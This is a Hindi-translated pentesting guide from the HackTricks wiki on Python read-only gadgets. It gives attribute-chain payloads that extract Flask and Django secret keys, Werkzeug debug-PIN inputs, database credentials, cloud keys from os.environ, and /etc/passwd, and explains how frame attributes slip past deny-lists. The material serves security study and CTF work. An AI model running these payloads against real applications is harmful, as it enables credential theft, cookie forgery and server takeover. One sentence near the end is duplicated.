# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Python के आंतरिक डेटा को पढ़ने वाले गैजेट

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

[**Python फ़ॉर्मैट स्ट्रिंग**](bypass-python-sandboxes/index.html#python-format-string) या [**क्लास प्रदूषण**](class-pollution-pythons-prototype-pollution.md) जैसी अलग-अलग कमज़ोरियाँ आपको **Python का आंतरिक डेटा पढ़ने की अनुमति दे सकती हैं, लेकिन कोड निष्पादित करने की नहीं**। इसलिए, पेंटेस्टर को इन पढ़ने की अनुमतियों का अधिकतम उपयोग करके **संवेदनशील विशेषाधिकार प्राप्त करने और कमज़ोरी को और गंभीर बनाने** की ज़रूरत होगी।

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask - गुप्त कुंजी पढ़ना

Flask एप्लिकेशन के मुख्य पेज पर संभवतः **`app`** ग्लोबल ऑब्जेक्ट होगा, जहाँ यह **गुप्त कुंजी कॉन्फ़िगर की जाती है**।

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

इस मामले में, [**Python सैंडबॉक्स को बायपास करने वाला पेज**](bypass-python-sandboxes/index.html) से **ग्लोबल ऑब्जेक्ट तक पहुँचने** वाले किसी भी गैजेट का इस्तेमाल करके इस ऑब्जेक्ट तक पहुँचना संभव है।

ऐसी स्थिति में, जहाँ **कमज़ोरी किसी दूसरी Python फ़ाइल में हो**, मुख्य फ़ाइल तक पहुँचने के लिए फ़ाइलों में आगे बढ़ने वाला गैजेट चाहिए, ताकि **ग्लोबल ऑब्जेक्ट `app.secret_key` तक पहुँचा** जा सके और इस कुंजी को जानकर [**विशेषाधिकार बढ़ाए** ](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign) जा सकें।

इस [राइटअप से](https://ctftime.org/writeup/36082) इस तरह का पेलोड:<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

**`app.secret_key` पढ़ने** के लिए इस पेलोड का इस्तेमाल करें। अगर मूल बग से आपको लिखने की क्षमता भी मिलती है (उदाहरण के लिए, क्लास प्रदूषण), तो इसी पथ का इस्तेमाल करके इसे बदला जा सकता है और अधिक विशेषाधिकार वाले Flask कुकीज़ पर हस्ताक्षर किए जा सकते हैं।

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug - machine_id और node uuid

[**इस राइटअप के इन पेलोड का इस्तेमाल करके**](https://vozec.fr/writeups/tweedle-dum-dee/), आप **machine_id** और **uuid** नोड तक पहुँच पाएँगे, जो **निजी बिट्स** हैं और [**Werkzeug पिन बनाने**](../../network-services-pentesting/pentesting-web/werkzeug.md) तथा `/console` में Python कंसोल तक पहुँचने के लिए आवश्यक हैं, बशर्ते **डिबग मोड सक्षम हो**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> ध्यान दें कि वेब पेज पर कुछ **त्रुटि** उत्पन्न करके आप **`app.py` का सर्वर पर मौजूद स्थानीय पथ** प्राप्त कर सकते हैं, जिससे आपको **पथ मिल जाएगा**।

अगर कमज़ोरी किसी दूसरी Python फ़ाइल में है, तो मुख्य Python फ़ाइल के ऑब्जेक्ट तक पहुँचने के लिए Flask की पिछली तरकीब देखें।

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django - SECRET_KEY और सेटिंग्स मॉड्यूल

एप्लिकेशन शुरू होने के बाद Django सेटिंग्स ऑब्जेक्ट `sys.modules` में कैश हो जाता है। केवल पढ़ने की क्षमता से आप **`SECRET_KEY`**, फ़ॉलबैक कुंजियाँ, डेटाबेस क्रेडेंशियल या हस्ताक्षर करने वाले सॉल्ट उजागर कर सकते हैं:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

अगर कमज़ोर गैजेट किसी दूसरे मॉड्यूल में है, तो पहले ग्लोबल्स में आगे बढ़ें:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` भी मौजूदा `SECRET_KEY` जितने ही मूल्यवान हैं: वे कुंजी बदलने की प्रक्रिया के दौरान पुराने हस्ताक्षरित मानों को अब भी मान्य ठहराते हैं।<sup>[[1]](#references)</sup> साथ ही, `SESSION_ENGINE` और `SESSION_SERIALIZER` भी उजागर करें, ताकि तुरंत पता चल सके कि प्रभाव केवल कुकी जालसाज़ी तक सीमित है या इससे भी गंभीर है। वेब पर प्रभाव के विवरण के लिए [**Django पेंटेस्टिंग पेज**](../../network-services-pentesting/pentesting-web/django.md) देखें।

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>मॉड्यूल लोडर गैजेट - सोर्स कोड और फ़ाइलें पढ़ना

लोड किए गए Python मॉड्यूल में आम तौर पर `__loader__` होता है। फ़ाइल-आधारित लोडर अक्सर `get_source()` और `get_data()` उपलब्ध कराते हैं, जो तब **केवल पढ़ने की क्षमता** देने वाले बेहतरीन तरीके हैं जब आप किसी मॉड्यूल ऑब्जेक्ट तक पहुँच सकते हों, लेकिन `open()` तक नहीं:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

यह **कॉन्फ़िगरेशन मॉड्यूल, ब्लूप्रिंट, हेल्पर फ़ाइलें या छिपे हुए रूट** डंप करने और API कुंजियाँ, DSN, फ़्लैग पाथ या अतिरिक्त गैजेट एंट्री पॉइंट हासिल करने के लिए बहुत उपयोगी है।

अगर आपके पास केवल सबक्लास एन्यूमरेशन है, तो इंडेक्स को हार्ड-कोड करने के बजाय नाम से लोडर खोजें:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>जनरेटर / कॉरूटीन फ़्रेम के ग्लोबल्स

अगर आप जनरेटर/कॉरूटीन ऑब्जेक्ट बना सकते हैं या उस तक पहुँच सकते हैं, तो उसका फ़्रेम किसी फ़ंक्शन `__globals__` गैजेट की ज़रूरत के **बिना ग्लोबल्स लीक कर सकता है**। यह उन फ़िल्टरों के विरुद्ध उपयोगी है जो केवल डंडर नामों को रोकते हैं और `gi_frame`, `ag_frame`, `cr_frame` या `f_globals` जैसी फ़्रेम विशेषताओं को भूल जाते हैं:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

फ़्रेम ग्लोबल्स मिलने के बाद, अन्य गैजेट्स की तरह ही आगे बढ़ें (`sys.modules`, सेटिंग्स ऑब्जेक्ट, `os.environ` आदि)। हाल के सैंडबॉक्स एस्केप में यह तरीका बार-बार फिर से खोजा गया है, क्योंकि `gi_frame` और `f_globals` डंडर विशेषताएँ नहीं हैं और अक्सर भोली डिनाय-लिस्ट से बच निकलती हैं।

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>लोड किए गए मॉड्यूल के ज़रिए पर्यावरण चर / क्लाउड क्रेडेंशियल

कई जेल अब भी कहीं न कहीं `os` या `sys` इम्पोर्ट करती हैं। पहले से इम्पोर्ट किए गए `os` मॉड्यूल तक पहुँचने और API टोकन, क्लाउड कुंजियाँ या फ़्लैग वाले **पर्यावरण चर** डंप करने के लिए, किसी भी पहुँच योग्य फ़ंक्शन के `__init__.__globals__` का दुरुपयोग किया जा सकता है:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

अगर सबक्लास इंडेक्स फ़िल्टर किया गया है, तो लोडर इस्तेमाल करें:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

अक्सर पर्यावरण चर ही वे एकमात्र सीक्रेट होते हैं जिनकी रीड एक्सेस से पूर्ण समझौते तक पहुँचने के लिए ज़रूरत पड़ती है (क्लाउड IAM कुंजियाँ, डेटाबेस URL, साइनिंग कुंजियाँ आदि)।

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Django-Unicorn क्लास पॉल्यूशन (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), प्रभावित संस्करण `<0.61.0`) में तैयार किए गए कंपोनेंट अनुरोधों के ज़रिए **क्लास पॉल्यूशन** संभव था। `__init__.__globals__` जैसा प्रॉपर्टी पाथ कंपोनेंट-मॉड्यूल के ग्लोबल्स और इम्पोर्ट किए गए मॉड्यूल तक पहुँच सकता था; एडवाइज़री में Django की `SECRET_KEY` और `os.environ` के मानों को ओवरराइट करने का उदाहरण दिया गया है, सिर्फ़ रीड-ओनली एक्सप्लॉइट के बजाय।<sup>[[5]](#references)</sup> यदि कोई अलग बग उसी ऑब्जेक्ट ग्राफ़ तक रीड एक्सेस देता है, तो वे ग्लोबल्स कोड निष्पादन की आवश्यकता के बिना कॉन्फ़िगरेशन और क्रेडेंशियल उजागर कर सकते हैं।

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>चेनिंग के लिए गैजेट संग्रह

हाल के CTF और pyjail शोध से पता चलता है कि केवल एट्रिब्यूट एक्सेस और सबक्लास एन्यूमरेशन का इस्तेमाल करके विश्वसनीय रीड चेन बनाई जा सकती हैं। [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker) जैसी समुदाय-संचालित सूचियों में सैकड़ों छोटे गैजेट दर्ज हैं, जिन्हें जोड़कर ऑब्जेक्ट्स से `__globals__` तक पहुँचा जा सकता है, `sys.modules` और अंततः संवेदनशील डेटा तक।<sup>[[2]](#references)</sup> कच्चे सबक्लास इंडेक्स के बजाय **एट्रिब्यूट/नाम-आधारित खोजों** को प्राथमिकता दें, क्योंकि Python संस्करणों और अतिरिक्त इम्पोर्ट की गई लाइब्रेरी के अनुसार `os._wrap_close`, `FileLoader`, `warnings.catch_warnings` आदि की स्थिति बदल जाती है। आदि की स्थिति Python संस्करणों और अतिरिक्त इम्पोर्ट की गई लाइब्रेरी के अनुसार बदल जाती है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Django क्रिप्टोग्राफ़िक साइनिंग दस्तावेज़](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Python सैंडबॉक्स गैजेट विकी](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / राइटअप](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – FCSC 2023 राइटअप](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Django-Unicorn क्लास पॉल्यूशन की कमज़ोरी, जिससे RCE, XSS, DoS और प्रमाणीकरण बायपास संभव है (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
